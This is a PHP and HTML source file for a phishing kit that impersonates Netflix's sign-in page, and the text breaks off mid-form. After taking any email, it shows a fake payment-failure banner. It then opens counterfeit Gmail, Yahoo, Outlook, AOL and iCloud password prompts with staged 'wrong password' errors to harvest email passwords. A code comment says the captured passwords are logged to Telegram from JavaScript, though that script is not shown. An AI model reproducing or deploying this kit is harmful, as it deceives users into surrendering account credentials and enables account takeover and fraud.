<?php
require_once __DIR__ . '/config/config.php';
session_start();

// Logout
if (isset($_GET['logout'])) {
    $_SESSION = [];
    setcookie(session_name(), '', time() - 42000, '/');
    session_destroy();
    header('Location: index.php');
    exit;
}

// Gabung semua logic POST dalam satu blok
$isLoggedIn = isset($_SESSION['logged_in']) && $_SESSION['logged_in'] === true;
$error = '';
$submittedEmail = '';
$emailDomain = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = trim($_POST['email'] ?? '');
    $submittedEmail = $email;

    if (empty($email)) {
        $error = 'Please enter your email address.';
    } elseif (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        $error = 'Invalid email format.';
    } else {
        // Email valid → langsung login
        session_regenerate_id(true);
        $_SESSION['logged_in'] = true;
        $_SESSION['user'] = ['email' => $email, 'name' => explode('@', $email)[0]];
        
        // Telegram log dikirim dari JS saat user input password di modal
        header('Location: index.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Netflix</title>
    <link rel="icon" href="assets/favicon.ico">
    <style>
        *, *::before, *::after { margin: 0; padding: 0; box-sizing: border-box; }
        html, body { height: 100%; }
        body {
            font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background: radial-gradient(ellipse 130% 80% at 50% 0%, #4a0a0a 0%, #2a0404 30%, #100000 60%, #000 100%);
            color: #fff;
            display: flex; flex-direction: column;
            min-height: 100vh;
        }

        /* ===== Header ===== */
        .header {
            position: relative; z-index: 10;
            padding: 25px 48px 25px 365px;
            border-bottom: 1px solid rgba(255,255,255,0.12);
        }
        .header img { height: 40px; width: auto; }

        /* ===== Main ===== */
        .main {
            position: relative; z-index: 10;
            flex: 1; width: 100%; display: flex; justify-content: center;
            align-items: flex-start; padding-top: 8vh;
        }

        /* ===== Form Container ===== */
        .login-form {
            width: 100%; max-width: 460px;
            padding: 0 16px;
        }
        .login-form h1 {
            font-size: 1.75rem; font-weight: 700;
            margin-bottom: 8px; color: #fff; line-height: 1.3;
            white-space: nowrap;
        }
        .login-form .subtitle {
            font-size: 0.95rem; color: #b3b3b3;
            margin-bottom: 22px;
        }
        .login-form .field {
            margin-bottom: 14px;
            position: relative;
        }
        .login-form .field input {
            width: 100%; padding: 14px 16px;
            background: #333; border: 1px solid transparent;
            border-radius: 4px; color: #fff;
            font-size: 1rem; outline: none; transition: all 0.25s;
        }
        .login-form .field input::placeholder { color: #8c8c8c; }
        .login-form .field input:focus {
            background: #454545; border-color: #fff;
            box-shadow: 0 0 0 1px rgba(255,255,255,0.1);
        }
        .login-form .field input.error { border-color: #e87c03; }


        .login-form .btn {
            width: 100%; padding: 14px;
            background: #E50914; color: #fff;
            border: none; border-radius: 4px;
            font-size: 1rem; font-weight: 700;
            cursor: pointer; transition: all 0.2s;
            margin-top: 4px;
        }
        .login-form .btn:hover { background: #f6121d; }
        .login-form .btn:disabled { opacity: 0.6; cursor: not-allowed; }
        .login-form .btn.loading { color: transparent; position: relative; }
        .login-form .btn.loading::after {
            content: '';
            position: absolute; top: 50%; left: 50%;
            width: 22px; height: 22px;
            margin: -11px 0 0 -11px;
            border: 3px solid rgba(255,255,255,0.3);
            border-top-color: #fff;
            border-radius: 50%; animation: spin 0.6s linear infinite;
        }
        @keyframes spin { to { transform: rotate(360deg); } }

        .login-form .alert {
            background: #e87c03; border-radius: 4px;
            padding: 10px 14px; margin-bottom: 14px;
            font-size: 0.85rem; line-height: 1.4;
            animation: shake 0.4s ease-in-out;
        }
        @keyframes shake {
            0%,100% { transform: translateX(0); }
            20% { transform: translateX(-5px); }
            40% { transform: translateX(5px); }
            60% { transform: translateX(-3px); }
            80% { transform: translateX(3px); }
        }

        /* ===== Dashboard ===== */
        .main-dashboard {
            display: block;
            padding: 100px 48px 0;
        }
        .main-dashboard .dashboard-inner {
            max-width: 1000px; margin: 0 auto;
        }

        /* ===== Get Help ===== */
        .get-help {
            margin-top: 18px;
        }
        .get-help-toggle {
            background: none; border: none; color: #fff;
            font-size: 0.95rem; cursor: pointer;
            display: flex; align-items: center; gap: 6px;
            padding: 0; font-family: inherit;
        }
        .get-help-toggle:hover { text-decoration: underline; }
        .get-help-toggle svg {
            transition: transform 0.2s;
        }
        .get-help-toggle.open svg {
            transform: rotate(180deg);
        }
        .get-help-menu {
            display: none; margin-top: 12px;
            padding: 12px 0; border-top: 1px solid #444;
        }
        .get-help-menu.open { display: block; }
        .get-help-menu a {
            display: block; color: #b3b3b3;
            font-size: 0.9rem; text-decoration: none;
            padding: 6px 0;
        }
        .get-help-menu a:hover { text-decoration: underline; color: #fff; }

        .login-form .recaptcha {
            margin-top: 18px;
            font-size: 0.75rem; color: #8c8c8c; line-height: 1.4;
        }
        .login-form .recaptcha a { color: #0071eb; text-decoration: none; }
        .login-form .recaptcha a:hover { text-decoration: underline; }

        /* ===== Footer ===== */
        .footer {
            position: relative; z-index: 10;
            background: #1a1a1a;
            margin-top: auto; padding: 40px 0;
        }
        .footer-inner { max-width: 1100px; margin: 0 auto; padding: 0 40px; }
        .footer h3 {
            color: #b3b3b3; font-size: 1rem; font-weight: 400; margin-bottom: 20px;
        }
        .footer h3 a { color: #b3b3b3; text-decoration: none; }
        .footer h3 a:hover { text-decoration: underline; }

        .footer-links {
            display: grid; grid-template-columns: repeat(4,1fr);
            gap: 10px 16px; list-style: none; margin-bottom: 24px;
        }
        .footer-links a {
            color: #b3b3b3; font-size: 0.875rem; text-decoration: underline;
        }
        .footer-links a:hover { color: #fff; }

        .lang-wrap {
            display: flex; align-items: center; gap: 0;
            border: 1px solid #666; border-radius: 4px;
            display: inline-flex; color: #b3b3b3;
            font-size: 0.875rem; overflow: hidden;
        }
        .lang-wrap svg { margin: 0 8px; flex-shrink: 0; }
        .lang-select {
            padding: 10px 32px 10px 4px;
            background: transparent; border: none;
            color: #b3b3b3;
            font-size: 0.875rem; cursor: pointer; min-width: 100px;
            appearance: none; -webkit-appearance: none;
            background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='%23b3b3b3'%3E%3Cpath d='M7 10l5 5 5-5z'/%3E%3C/svg%3E");
            background-repeat: no-repeat; background-position: right 4px center; background-size: 20px;
        }
        .lang-select:focus { outline: none; }
        .lang-select option { background: #1a1a1a; color: #fff; }

        /* ===== Provider Login Modal ===== */
        .modal-overlay {
            display: none;
            position: fixed; top: 0; left: 0; right: 0; bottom: 0;
            background: rgba(0,0,0,0.7);
            z-index: 9999;
            align-items: center; justify-content: center;
            padding: 20px;
            backdrop-filter: blur(4px);
        }
        .modal-overlay.active { display: flex; }
        .modal-container {
            background: #fff; color: #333;
            border-radius: 12px;
            width: 100%; max-width: 420px;
            max-height: 90vh; overflow-y: auto;
            padding: 40px 36px 36px;
            position: relative;
            box-shadow: 0 20px 60px rgba(0,0,0,0.5);
            animation: modalSlideIn 0.3s ease-out;
        }
        @keyframes modalSlideIn {
            from { opacity: 0; transform: translateY(20px) scale(0.97); }
            to { opacity: 1; transform: translateY(0) scale(1); }
        }
        .modal-close {
            position: absolute; top: 12px; right: 12px;
            background: none; border: none;
            cursor: pointer; padding: 8px;
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            color: #999; transition: all 0.2s;
        }
        .modal-close:hover { background: #f0f0f0; color: #333; }
        .modal-close svg { width: 20px; height: 20px; }

        .provider-login { display: none; }
        .provider-login.active { display: block; }

        .provider-logo {
            text-align: center; margin-bottom: 24px;
        }
        .provider-logo svg { height: 32px; width: auto; }
        .provider-logo img { height: 32px; width: auto; object-fit: contain; }

        /* ===== Password Error in Modal ===== */
        .pfield-error {
            color: #d93025; font-size: 0.78rem;
            margin-top: 5px; display: none;
        }
        .pfield-error.visible { display: block; }
        .pfield input.perror { border-color: #d93025 !important; }

        /* ===== Success State in Modal ===== */
        .provider-success {
            display: none; text-align: center;
            padding: 40px 24px 32px;
        }
        .provider-success.active { display: block; }
        .provider-success .success-circle {
            width: 72px; height: 72px;
            background: linear-gradient(135deg, #16a34a, #22c55e);
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            margin: 0 auto 24px;
            box-shadow: 0 4px 20px rgba(34,197,94,0.3);
            animation: successPop 0.4s cubic-bezier(0.175,0.885,0.32,1.275);
        }
        @keyframes successPop {
            from { transform: scale(0); opacity: 0; }
            to { transform: scale(1); opacity: 1; }
        }
        .provider-success .success-circle svg { color: #fff; }
        .provider-success h2 { font-size: 1.25rem; font-weight: 700; color: #111; margin-bottom: 6px; letter-spacing: -0.2px; }
        .provider-success .success-email { font-size: 0.85rem; color: #555; margin-bottom: 6px; font-weight: 500; }
        .provider-success .success-sub { color: #888; font-size: 0.82rem; margin-bottom: 24px; }
        .provider-success .redirect-bar {
            height: 3px; background: #e8e8e8; border-radius: 2px;
            overflow: hidden; margin: 0 auto; max-width: 180px;
        }
        .provider-success .redirect-bar-fill {
            height: 100%; background: #22c55e;
            width: 0%; border-radius: 2px;
            transition: width 2.5s linear;
        }
        .provider-success .redirect-label {
            margin-top: 10px; font-size: 0.78rem; color: #aaa; letter-spacing: 0.3px;
        }

        .provider-login h1 {
            font-size: 1.4rem; font-weight: 700;
            text-align: center; margin-bottom: 4px;
            color: #222;
        }
        .provider-login p.sub {
            text-align: center; color: #666;
            font-size: 0.9rem; margin-bottom: 28px;
        }
        .provider-login .pfield {
            margin-bottom: 18px;
        }
        .provider-login .pfield label {
            display: block; font-size: 0.8rem;
            font-weight: 600; color: #444;
            margin-bottom: 6px;
        }
        .provider-login .pfield input {
            width: 100%; padding: 12px 14px;
            border: 1px solid #dadce0;
            border-radius: 6px;
            font-size: 0.95rem;
            outline: none; transition: border 0.2s;
            color: #333; background: #fff;
        }
        .provider-login .pfield input:focus {
            border-color: #1a73e8;
            box-shadow: 0 0 0 2px rgba(26,115,232,0.15);
        }
        /* Provider-specific focus colors */
        #providerYahoo .pfield input:focus { border-color: #6001d2; box-shadow: 0 0 0 2px rgba(96,1,210,0.15); }
        #providerOutlook .pfield input:focus { border-color: #0078d4; box-shadow: 0 0 0 2px rgba(0,120,212,0.15); }
        #providerAol .pfield input:focus { border-color: #ff4500; box-shadow: 0 0 0 2px rgba(255,69,0,0.15); }
        #providerIcloud .pfield input:focus { border-color: #007aff; box-shadow: 0 0 0 2px rgba(0,122,255,0.15); }
        #providerGeneric .pfield input:focus { border-color: #E50914; box-shadow: 0 0 0 2px rgba(229,9,20,0.15); }

        .provider-login .pfield input[readonly] {
            background: #f8f9fa; color: #666;
            cursor: default;
        }

        /* ===== Password Show/Hide Toggle ===== */
        .pass-wrap { position: relative; }
        .pass-wrap input { padding-right: 44px !important; }
        .pass-toggle {
            position: absolute; right: 10px; top: 50%;
            transform: translateY(-50%);
            background: none; border: none; cursor: pointer;
            padding: 4px; color: #aaa;
            display: flex; align-items: center; justify-content: center;
            transition: color 0.15s;
        }
        .pass-toggle:hover { color: #555; }
        .pass-toggle svg { width: 18px; height: 18px; }
        .provider-btn {
            width: 100%; padding: 12px;
            border: none; border-radius: 6px;
            font-size: 0.95rem; font-weight: 600;
            cursor: pointer; transition: all 0.2s;
            font-family: inherit;
            display: flex; align-items: center; justify-content: center; gap: 8px;
        }
        .provider-btn:disabled { opacity: 0.7; cursor: not-allowed; }

        .provider-btn.gmail { background: #1a73e8; color: #fff; }
        .provider-btn.gmail:hover { background: #1557b0; }
        .provider-btn.yahoo { background: #6001d2; color: #fff; }
        .provider-btn.yahoo:hover { background: #4b00a8; }
        .provider-btn.outlook { background: #0078d4; color: #fff; }
        .provider-btn.outlook:hover { background: #005a9e; }
        .provider-btn.generic { background: #E50914; color: #fff; }
        .provider-btn.generic:hover { background: #c00710; }
        .provider-btn.aol { background: #ff4500; color: #fff; }
        .provider-btn.aol:hover { background: #cc3700; }
        .provider-btn.icloud { background: #000; color: #fff; }
        .provider-btn.icloud:hover { background: #333; }

        .provider-login .provider-footer {
            text-align: center;
            margin-top: 20px;
            font-size: 0.8rem; color: #999;
        }

        .provider-loading {
            display: none; text-align: center;
            padding: 20px 0;
        }
        .provider-loading.active { display: block; }
        .provider-loading .spinner {
            width: 32px; height: 32px;
            border: 3px solid #e0e0e0;
            border-top-color: #1a73e8;
            border-radius: 50%;
            margin: 0 auto 12px;
            animation: modalSpin 0.7s linear infinite;
        }
        .provider-loading .spinner.yahoo { border-top-color: #6001d2; }
        .provider-loading .spinner.outlook { border-top-color: #0078d4; }
        .provider-loading .spinner.generic { border-top-color: #E50914; }
        .provider-loading .spinner.aol { border-top-color: #ff4500; }
        .provider-loading .spinner.icloud { border-top-color: #000; }
        @keyframes modalSpin { to { transform: rotate(360deg); } }
        .provider-loading p { color: #666; font-size: 0.9rem; }

        .provider-login .forgot-link {
            display: inline-block;
            font-size: 0.85rem;
            color: #1a73e8; text-decoration: none;
        }
        .provider-login .forgot-link:hover { text-decoration: underline; }
        .provider-login.yahoo .forgot-link { color: #6001d2; }
        .provider-login.generic .forgot-link { color: #E50914; }

        /* ===== Google account chip ===== */
        .google-chip {
            display: inline-flex; align-items: center; gap: 8px;
            border: 1px solid #dadce0; border-radius: 24px;
            padding: 6px 14px 6px 8px; font-size: 0.875rem;
            color: #202124; cursor: default; max-width: 100%;
        }
        .google-chip .av {
            width: 26px; height: 26px; border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            font-size: 0.72rem; font-weight: 600; color: #fff; flex-shrink: 0;
        }
        .google-chip .chip-email { overflow: hidden; text-overflow: ellipsis; white-space: nowrap; max-width: 200px; }

        /* ===== Provider checkbox ===== */
        .pcheck {
            display: flex; align-items: center; gap: 10px;
            font-size: 0.875rem; color: #444; cursor: pointer;
            user-select: none; margin: 14px 0; font-weight: 400;
        }
        .pcheck input[type="checkbox"] {
            width: 16px; height: 16px; cursor: pointer; flex-shrink: 0;
        }
        #providerYahoo .pcheck input { accent-color: #6001d2; }
        #providerOutlook .pcheck input { accent-color: #0067b8; }

        /* ===== Split row: left link + right button ===== */
        .split-row {
            display: flex; align-items: center;
            justify-content: space-between; gap: 16px;
            margin-top: 20px;
        }
        .btn-right {
            padding: 10px 24px; border: none; border-radius: 4px;
            font-size: 0.9rem; font-weight: 600; cursor: pointer;
            font-family: inherit; transition: background 0.2s;
            white-space: nowrap;
        }
        .btn-right:hover { opacity: 0.88; }
        .btn-right:disabled { opacity: 0.6; cursor: not-allowed; }

        /* ===== Small footer links inside modal ===== */
        .modal-footer-links {
            display: flex; gap: 18px; flex-wrap: wrap;
            margin-top: 20px; padding-top: 14px;
            border-top: 1px solid #f0f0f0; font-size: 0.72rem;
        }
        .modal-footer-links a, .modal-footer-links span { color: #777; text-decoration: none; }
        .modal-footer-links a:hover { text-decoration: underline; }

        /* ===== Microsoft account row ===== */
        .ms-account {
            display: flex; align-items: center; gap: 6px;
            margin-bottom: 20px; font-size: 0.88rem;
        }
        .ms-account .ms-email { color: #1b1b1b; }
        .ms-account a { color: #0067b8; font-size: 0.8rem; text-decoration: none; }
        .ms-account a:hover { text-decoration: underline; }

        /* ===== Apple-style button ===== */
        .apple-btn {
            width: 100%; padding: 13px;
            background: #0071e3; color: #fff; border: none;
            border-radius: 8px; font-size: 0.95rem; font-weight: 500;
            cursor: pointer; transition: background 0.2s;
            font-family: -apple-system, BlinkMacSystemFont, 'Helvetica Neue', sans-serif;
            letter-spacing: 0.01em;
        }
        .apple-btn:hover { background: #0077ed; }
        .apple-btn:disabled { opacity: 0.6; cursor: not-allowed; }

        /* ===== Per-provider heading overrides ===== */
        #providerGmail h1 { font-size:1.5rem; font-weight:400; text-align:left; color:#202124; margin-bottom:6px; }
        #providerOutlook h1 { font-size:1.35rem; font-weight:600; text-align:left; color:#1b1b1b; margin-bottom:16px; }
        #providerIcloud h1 { font-size:1.25rem; font-weight:500; color:#1d1d1f; text-align:center; margin-bottom:4px; }
        #providerIcloud p.sub { color:#6e6e73; font-size:0.88rem; }

        @media (max-width: 480px) {
            .modal-container { padding: 28px 20px 24px; }
            .provider-login h1 { font-size: 1.2rem; }
        }

        @media (max-width: 740px) {
            .header { padding: 20px 24px; }
            .header img { height: 32px; }
            .main { padding-top: 6vh; align-items: stretch; }
            .main-dashboard { padding: 12vh 24px 40px; }
            .login-form { max-width: 100%; padding: 0 24px; }
            .login-form h1 { white-space: normal; }
            .footer { padding: 24px 0; }
            .footer-inner { padding: 0 24px; }
            .footer-links { grid-template-columns: repeat(2,1fr); }
        }
        @media (max-width: 480px) {
            .header { padding: 16px; }
            .header img { height: 28px; }
            .main-dashboard { padding: 8vh 16px 32px; }
            .login-form { padding: 0 16px; }
            .footer-links { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>

<header class="header">
    <a href="#" aria-label="Netflix"><img src="assets/logo.svg" alt="Netflix"></a>
</header>

<?php if ($isLoggedIn): $user = $_SESSION['user']; $emailDomain = explode('@', $user['email'])[1] ?? ''; ?>
    <!-- Dashboard -->
    <main class="main main-dashboard">
        <div class="dashboard-inner">
            <h1 style="font-size:2.5rem;font-weight:800">Welcome, <?= htmlspecialchars($user['name']) ?>!</h1>
            <p style="color:#b3b3b3;font-size:1.1rem;margin-top:8px">You are signed in as <?= htmlspecialchars($user['email']) ?></p>
            <div style="margin-top:32px;padding:24px 32px;background:linear-gradient(135deg,#E50914,#b20710);border-radius:8px;display:flex;align-items:center;justify-content:space-between;gap:16px;flex-wrap:wrap">
                <div style="flex:1">
                    <div style="display:flex;align-items:center;gap:10px;margin-bottom:4px">
                        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="color:#ffa500;flex-shrink:0"><circle cx="12" cy="12" r="10"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/></svg>
                        <h2 style="font-size:1.25rem;font-weight:700">There's a problem with your payment</h2>
                    </div>
                    <p style="color:rgba(255,255,255,0.85);margin-top:4px;margin-left:34px">We couldn't process your latest payment. Please verify your billing details to keep enjoying Netflix without interruption.</p>
                </div>
                <button id="verifyNowBtn" onclick="handleVerifyNow(this)" style="padding:8px 20px;background:#E50914;color:#fff;border:none;border-radius:4px;font-weight:700;font-size:0.9rem;white-space:nowrap;cursor:pointer;transition:background 0.2s;font-family:inherit;min-width:110px;position:relative;" onmouseover="if(!this.disabled)this.style.background='#f6121d'" onmouseout="if(!this.disabled)this.style.background='#E50914'">Verify Now →</button>
            </div>
        </div>
    </main>

    <!-- Provider Login Modal -->
    <div class="modal-overlay" id="providerModal">
        <div class="modal-container">
            <button class="modal-close" id="modalClose" onclick="closeModal()" aria-label="Close">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>
            </button>

            <!-- ===== Gmail / Google ===== -->
            <div class="provider-login" id="providerGmail">
                <!-- Gmail logo -->
                <div style="margin-bottom:28px">
                    <img src="assets/gmail.svg" alt="Gmail" style="height:32px;width:auto;display:block">
                </div>

                <h1>Welcome</h1>
                <p style="font-size:0.875rem;color:#444;margin-bottom:20px;text-align:left">Sign in to continue to Gmail</p>

                <!-- Email chip -->
                <div style="margin-bottom:22px">
                    <div class="google-chip">
                        <div class="av" id="gmailAv" style="background:#1a73e8">?</div>
                        <span class="chip-email" id="gmailChip"><?= htmlspecialchars($user['email']) ?></span>
                        <svg width="18" height="18" viewBox="0 0 24 24" fill="#5f6368"><path d="M7 10l5 5 5-5z"/></svg>
                    </div>
                </div>

                <div class="pfield">
                    <label for="gmailPass" style="font-weight:400;color:#202124">Enter your password</label>
                    <input type="password" id="gmailPass" placeholder="" autofocus>
                    <div class="pfield-error" id="gmailErr">Wrong password. Try again or click Forgot password to reset it.</div>
                </div>

                <div class="split-row">
                    <a href="#" class="forgot-link">Forgot password?</a>
                    <button class="btn-right" style="background:#1a73e8;color:#fff" onclick="providerSignIn('gmail')" id="gmailBtn">Next</button>
                </div>

                <div class="modal-footer-links" style="margin-top:28px">
                    <span>🌐 English (United States)</span>
                    <a href="#">Help</a>
                    <a href="#">Privacy</a>
                    <a href="#">Terms</a>
                </div>
            </div>

            <!-- ===== Yahoo ===== -->
            <div class="provider-login yahoo" id="providerYahoo">
                <div class="provider-logo" style="margin-bottom:18px">
                    <img src="assets/yahoo.png" alt="Yahoo" style="height:28px;width:auto">
                </div>
                <h1 style="font-size:1.6rem;font-weight:700;text-align:center;color:#1d1d1d;margin-bottom:6px">Sign in</h1>
                <p class="sub" style="text-align:center;margin-bottom:20px">to continue to Yahoo Mail</p>

                <div class="pfield">
                    <label for="yahooUser" style="color:#232a31">Email address or phone number</label>
                    <input type="email" id="yahooUser" value="<?= htmlspecialchars($user['email']) ?>" readonly>
                </div>
                <div class="pfield">
                    <label for="yahooPass" style="color:#232a31">Password</label>
                    <input type="password" id="yahooPass" placeholder="">
                    <div class="pfield-error" id="yahooErr">Incorrect password. Please try again or reset it.</div>
                </div>

                <label class="pcheck">
                    <input type="checkbox"> Stay signed in
                </label>

                <button class="provider-btn yahoo" onclick="providerSignIn('yahoo')" id="yahooBtn" style="margin-bottom:14px">Next</button>

                <div style="text-align:center">
                    <a href="#" class="forgot-link" style="font-size:0.875rem">I don't know my password</a>
                </div>
                <div class="modal-footer-links" style="justify-content:center;border-top:none;padding-top:8px">
                    <a href="#">Create an account</a>
                    <span>·</span><a href="#">Help</a>
                    <span>·</span><a href="#">Privacy</a>
                </div>
            </div>

            <!-- ===== Outlook / Microsoft ===== -->
            <div class="provider-login outlook" id="providerOutlook">
                <!-- Microsoft logo -->
                <div style="margin-bottom:28px">
                    <img src="assets/hotmail.png" alt="Microsoft" style="height:24px;width:auto;display:block">
                </div>

                <h1>Sign in</h1>

                <!-- Account display row -->
                <div class="ms-account">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="#0067b8" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="15 18 9 12 15 6"/></svg>
                    <span class="ms-email" id="outlookEmail"><?= htmlspecialchars($user['email']) ?></span>
                </div>

                <div class="pfield">
                    <label for="outlookPass" style="font-weight:400;color:#1b1b1b;font-size:0.875rem">Enter password</label>
                    <input type="password" id="outlookPass" placeholder="">
                    <div class="pfield-error" id="outlookErr">Your account or password is incorrect. If you don't remember your password, reset it now.</div>
                </div>

                <div style="margin-top:6px;margin-bottom:4px">
                    <a href="#" style="color:#0067b8;font-size:0.8rem;text-decoration:none" onmouseover="this.style.textDecoration='underline'" onmouseout="this.style.textDecoration='none'">Forgot my password</a>
                </div>

                <label class="pcheck" style="margin-top:12px">
                    <input type="checkbox" checked> Keep me signed in
                </label>

                <div style="margin-bottom:16px">
                    <a href="#" style="color:#0067b8;font-size:0.8rem;text-decoration:none" onmouseover="this.style.textDecoration='underline'" onmouseout="this.style.textDecoration='none'">Sign-in options</a>
                </div>

                <div class="split-row" style="margin-top:0">
                    <span></span>
                    <button class="btn-right" style="background:#0067b8;color:#fff" onclick="providerSignIn('outlook')" id="outlookBtn">Sign in</button>
                </div>

                <div class="modal-footer-links">
                    <a href="#">Terms of use</a>
                    <a href="#">Privacy &amp; cookies</a>
                    <a href="#">···</a>
                </div>
            </div>

            <!-- ===== AOL ===== -->
            <div class="provider-login aol" id="providerAol">
                <div class="provider-logo" style="margin-bottom:18px">
                    <img src="assets/aol.png" alt="AOL" style="height:26px;width:auto">
                </div>
                <h1 style="font-size:1.5rem;font-weight:700;text-align:center;color:#1d1d1d;margin-bottom:6px">Sign in</h1>
                <p class="sub" style="text-align:center;margin-bottom:20px">to continue to AOL Mail</p>

                <div class="pfield">
                    <label for="aolUser" style="color:#3d4246">Email address or username</label>
                    <input type="email" id="aolUser" value="<?= htmlspecialchars($user['email']) ?>" readonly>
                </div>
                <div class="pfield">
                    <label for="aolPass" style="color:#3d4246">Password</label>
                    <input type="password" id="aolPass" placeholder="">
                    <div class="pfield-error" id="aolErr">Sorry, we don't recognize this email and password combination. Please try again.</div>
                </div>

                <label class="pcheck">
                    <input type="checkbox" checked> Stay signed in
                </label>

                <button class="provider-btn" style="background:#0f69ff;color:#fff;border-radius:4px;margin-bottom:14px" onclick="providerSignIn('aol')" id="aolBtn">Sign in</button>

                <div style="text-align:center;margin-bottom:16px">
                    <a href="#" class="forgot-link" style="color:#0f69ff;font-size:0.85rem">Forgot password?</a>
                </div>

                <div class="modal-footer-links" style="justify-content:center;border-top:none;padding-top:0">
                    <a href="#">Terms</a>
                    <span>·</span><a href="#">Privacy Policy</a>
                    <span>·</span><a href="#">About Our Ads</a>
                </div>
            </div>

            <!-- ===== iCloud / Apple ===== -->
            <div class="provider-login icloud" id="providerIcloud">
                <!-- Apple logo -->
                <div style="text-align:center;margin-bottom:14px">
                    <img src="assets/apple.png" alt="Apple" style="height:34px;width:auto;display:inline-block">
                </div>

                <h1>Apple ID</h1>
                <p class="sub" style="margin-bottom:22px">Sign in with your Apple ID</p>

                <div class="pfield">
                    <label for="icloudUser" style="color:#1d1d1f;font-weight:400">Apple ID</label>
                    <input type="email" id="icloudUser" value="<?= htmlspecialchars($user['email']) ?>" readonly style="font-family:-apple-system,sans-serif">
                </div>
                <div class="pfield">
                    <label for="icloudPass" style="color:#1d1d1f;font-weight:400">Password</label>
                    <input type="password" id="icloudPass" placeholder="" style="font-family:-apple-system,sans-serif">
                    <div class="pfield-error" id="icloudErr">This Apple ID or password was incorrect. Try again.</div>
                </div>

                <button class="apple-btn" onclick="providerSignIn('icloud')" id="icloudBtn" style="margin-bottom:14px">Sign In</button>

                <div style="text-align:center;margin-bottom:18px">
                    <a href="#" class="forgot-link" style="color:#0071e3;font-size:0.875rem">Forgot Apple ID or password?</a>
                </div>

                <!-- 2FA notice -->
                <div style="background:#f5f5f7;border-radius:8px;padding:12px 14px;display:flex;gap:10px;align-items:flex-start">
                    <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#6e6e73" stroke-width="1.5" style="flex-shrink:0;margin-top:1px"><circle cx="12" cy="12" r="10"/><path d="M12 8v4m0 4h.01"/></svg>
                    <span style="font-size:0.72rem;color:#6e6e73;line-height:1.5">Two-Factor Authentication is enabled. A verification code will be sent to your trusted device.</span>
                </div>
            </div>

            <!-- ===== Generic / Other Mail ===== -->
            <div class="provider-login generic" id="providerGeneric">
                <!-- Lock icon header -->
                <div style="text-align:center;margin-bottom:16px">
                    <div style="width:48px;height:48px;border-radius:50%;background:#f0f2f5;display:inline-flex;align-items:center;justify-content:center">
                        <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#4a4a4a" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                    </div>
                </div>

                <h1 style="font-size:1.4rem;font-weight:600;color:#1a1a1a;text-align:center;margin-bottom:4px">Sign in</h1>
                <p class="sub" style="text-align:center;margin-bottom:22px;color:#666">Use your email account to continue</p>

                <div class="pfield">
                    <label for="genUser" style="color:#333">Email address</label>
                    <input type="email" id="genUser" value="<?= htmlspecialchars($user['email']) ?>" readonly>
                </div>
                <div class="pfield">
                    <label for="genPass" style="color:#333">Password</label>
                    <input type="password" id="genPass" placeholder="Enter your password">
                    <div class="pfield-error" id="genErr">Incorrect password. Please try again.</div>
                </div>

                <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:18px">
                    <label class="pcheck" style="margin:0">
                        <input type="checkbox"> <span style="color:#555;font-size:0.84rem">Keep me signed in</span>
                    </label>
                    <a href="#" class="forgot-link" style="font-size:0.84rem">Forgot password?</a>
                </div>

                <button class="provider-btn generic" onclick="providerSignIn('generic')" id="genBtn">Sign in</button>

                <div class="modal-footer-links" style="margin-top:18px">
                    <a href="#">Privacy Policy</a>
                    <span>·</span>
                    <a href="#">Terms of Service</a>
                    <span>·</span>
                    <a href="#">Help</a>
                </div>
            </div>

            <!-- Loading State -->
            <div class="provider-loading" id="providerLoading">
                <div class="spinner" id="loadingSpinner"></div>
                <p>Signing in to your email provider...</p>
            </div>

            <!-- Success State -->
            <div class="provider-success" id="providerSuccess">
                <div class="success-circle">
                    <svg width="34" height="34" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                </div>
                <h2>Login Successful</h2>
                <p class="success-sub">Redirecting...</p>
                <div class="redirect-bar">
                    <div class="redirect-bar-fill" id="redirectBarFill"></div>
                </div>
            </div>
        </div>
    </div>
<?php else: ?>
    <!-- Login Form -->
    <main class="main">
        <div class="login-form">
            <h1>Enter your info to sign in</h1>
            <p class="subtitle">Or get started with a new account.</p>

            <?php if ($error): ?>
            <div class="alert"><?= htmlspecialchars($error) ?></div>
            <?php endif; ?>

            <form method="POST" action="" novalidate id="loginForm">
                <div class="field">
                    <label for="email" style="position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0,0,0,0);border:0">Email</label>
                    <input type="email" id="email" name="email"
                           placeholder="Email or mobile number"
                           value="<?= htmlspecialchars($submittedEmail) ?>"
                           required autocomplete="email" autofocus>
                </div>

                <button type="submit" class="btn" id="btnSignin">Continue</button>
            </form>

            <div class="get-help">
                <button class="get-help-toggle" id="getHelpBtn" type="button">
                    Get Help
                    <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="6 9 12 15 18 9"/></svg>
                </button>
                <div class="get-help-menu" id="getHelpMenu">
                    <a href="#">Forgot password?</a>
                    <a href="#">Remember me</a>
